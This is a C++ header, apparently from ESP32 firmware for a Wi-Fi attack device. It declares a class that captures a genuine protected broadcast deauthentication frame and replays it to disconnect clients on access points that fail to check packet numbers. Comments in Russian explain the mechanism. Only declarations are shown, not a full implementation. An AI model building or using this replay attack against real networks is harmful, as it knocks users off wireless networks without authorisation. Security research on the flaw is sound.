#pragma once

#include "../sniffer/sniffer.hpp"
#include <freertos/FreeRTOS.h>
#include <atomic>
#include <cstdint>
#include <span>
#include <vector>

constexpr size_t kIgtkMaxFrameLen = 160;

// IGTK replay (CVE-2023-21061): пассивный перехват + повтор защищённого
// (PMF/802.11w) broadcast-кадра деаутентификации/disassociation.
//
// В отличие от обычного deauth-спама, такой кадр несёт корректный
// Management MIC (BIP, под IGTK реальной точки доступа), поэтому клиенты
// с включённым PMF не отбрасывают его как подделку. Мы ничего не подделываем -
// просто один раз сохраняем настоящий такой кадр, когда AP сама его легитимно
// отправит (например, при обычном отключении какого-то клиента), и повторяем
// его позже по команде. Срабатывает только если AP не проверяет packet
// number (PN) повторно присланного кадра - в этом и состоит уязвимость;
// не все прошивки AP ей подвержены.
class IgtkReplayManager
{
public:
    static IgtkReplayManager& GetInstance();

    void Initialize();

    void SetPassiveCapture(bool enabled);
    bool IsPassiveCaptureEnabled() const;

    // Вызывается из promiscuous-коллбэка сниффера для каждого Management-кадра.
    void ProcessManagementFrame(std::span<const uint8_t> rawFrame);

    bool IsCaptured() const { return captured_.load(); }
    MacAddress GetCapturedBssid() const { return capturedBssid_; }
    size_t GetCapturedLength() const { return capturedLen_; }
    uint32_t GetReplayCount() const { return replaysSent_.load(); }

    // Для передачи перехваченного кадра на хост (JSON-лог captures) - отдаётся
    // ровно один раз на новый перехват, чтобы не слать одно и то же повторно.
    bool IsReported() const { return reported_.load(); }
    void MarkReported() { reported_.store(true); }
    std::vector<uint8_t> GetCapturedFrameBytes() const;

    void Replay();
    void ClearCapture();

private:
    IgtkReplayManager() = default;
    ~IgtkReplayManager() = default;

    IgtkReplayManager(const IgtkReplayManager&) = delete;
    IgtkReplayManager& operator=(const IgtkReplayManager&) = delete;

    std::atomic<bool> passiveCapture_{false};
    std::atomic<bool> captured_{false};
    std::atomic<bool> reported_{false};
    std::atomic<uint32_t> replaysSent_{0};

    portMUX_TYPE captureMux_ = portMUX_INITIALIZER_UNLOCKED;
    uint8_t capturedFrame_[kIgtkMaxFrameLen]{};
    size_t capturedLen_{0};
    MacAddress capturedBssid_{};
};
